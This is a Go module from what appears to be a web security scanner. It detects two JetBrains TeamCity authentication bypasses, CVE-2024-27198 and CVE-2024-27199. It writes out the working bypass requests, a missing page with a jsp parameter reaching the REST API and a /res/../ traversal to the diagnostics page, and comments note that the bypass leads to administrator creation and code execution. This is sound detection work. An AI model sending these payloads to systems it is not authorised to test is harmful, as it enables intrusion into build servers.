package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(TeamCity{}) }

const (
	ruleTeamCityBypass    = "app.teamcity.cve-2024-27198" //nolint:gosec // a rule ID, not a credential
	ruleTeamCityTraversal = "app.teamcity.cve-2024-27199"
)

var teamcityServer = regexp.MustCompile(`<server version="([^"]+)"`)

// TeamCity checks JetBrains TeamCity On-Premises for CVE-2024-27198
// (before 2023.11.4): a page that doesn't exist, asked with
// ?jsp=<path>;.jsp, forwards to that path without authentication, so the
// REST API is open to anyone (creating administrators and access tokens,
// then running builds: code). Exploited widely (CISA KEV).
//
// On TeamCity (its TeamCity-Node-Id header or login page), it asks for
// /app/rest/server (refused without credentials), then for it through a
// missing page's jsp parameter: the server's description (its version)
// served that way is the finding.
//
// And for CVE-2024-27199 (before 2023.11.4 too): a few pages behind the
// login (the diagnostics page, the HTTPS settings) are served without it
// through ../ from a public path. It asks /admin/diagnostic.jsp (refused
// without credentials), then /res/../admin/diagnostic.jsp, sent as
// written: the diagnostics page served is the finding.
//
// GET requests only; they read the version and the diagnostics page.
// Validated on 2023.11.3 and 2023.11.4 in test/labs/teamcity.
type TeamCity struct{}

func (TeamCity) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.teamcity",
		Name: "JetBrains TeamCity authentication bypasses (CVE-2024-27198, CVE-2024-27199)",
		Description: "On TeamCity, asks a missing page for ?jsp=/app/rest/server;.jsp after /app/rest/server is refused: " +
			"the server's description served that way means the REST API is open without credentials. And asks " +
			"/res/../admin/diagnostic.jsp: the diagnostics page served means pages behind the login are open. GET requests only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "teamcity", "java", "auth"},
		Rules:         []string{ruleTeamCityBypass, ruleTeamCityTraversal},
	}
}

func (TeamCity) Run(ctx context.Context, env *engine.Env) error {
	teamcity := false
	for _, ex := range pages(env) {
		if ex.Response.Header.Get("TeamCity-Node-Id") != "" || bytes.Contains(ex.Body, []byte("TeamCity")) {
			teamcity = true
			break
		}
	}
	if !teamcity {
		return nil
	}
	teamcityJSP(ctx, env)
	teamcityRes(ctx, env)
	return nil
}

// teamcityRes asks the diagnostics page through /res/../ (CVE-2024-27199).
func teamcityRes(ctx context.Context, env *engine.Env) {
	direct, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/admin/diagnostic.jsp"}).String())
	if err != nil || direct.Response.StatusCode == http.StatusOK {
		return // open anyway, or not reachable
	}
	const path = "/res/../admin/diagnostic.jsp"
	req, err := rawRequest(ctx, env, http.MethodGet, path, "")
	if err != nil {
		return
	}
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte("diagnosticDetails")) {
		return
	}
	ev := ex.Evidence()
	ev.Payload = path
	ev.Highlight = "diagnosticDetails"
	ev.Data = map[string]string{"shown": "the diagnostics page was served through /res/../; /admin/diagnostic.jsp itself " +
		"was refused (" + direct.Response.Status + ")"}
	u := env.Target.ResolveReference(&url.URL{Path: "/"}).String() + strings.TrimPrefix(path, "/")
	env.Emit(finding.Finding{RuleID: ruleTeamCityTraversal, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u, Method: http.MethodGet}, Evidence: ev})
}

// teamcityJSP asks the REST API through a missing page's jsp
// (CVE-2024-27198).
func teamcityJSP(ctx context.Context, env *engine.Env) {
	rest := env.Target.ResolveReference(&url.URL{Path: "/app/rest/server"}).String()
	direct, err := env.HTTP.Get(ctx, rest)
	if err != nil || direct.Response.StatusCode == http.StatusOK {
		return // open anyway, or not reachable: not a bypass
	}
	missing := "/yw" + strings.ToLower(inject.Letters(10))
	probe := env.Target.ResolveReference(&url.URL{Path: missing, RawQuery: "jsp=/app/rest/server;.jsp"}).String()
	ex, err := env.HTTP.Get(ctx, probe)
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return
	}
	m := teamcityServer.FindSubmatch(ex.Body)
	if m == nil {
		return
	}
	ev := ex.Evidence()
	ev.Payload = missing + "?jsp=/app/rest/server;.jsp"
	ev.Highlight = string(m[0])
	ev.Data = map[string]string{"version": string(m[1]),
		"shown": "the REST API's server description was served through a missing page's jsp parameter; /app/rest/server " +
			"itself was refused (" + direct.Response.Status + ")"}
	env.Emit(finding.Finding{RuleID: ruleTeamCityBypass, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: probe, Method: http.MethodGet, Parameter: "jsp", ParameterIn: "query"},
		Evidence: ev})
}
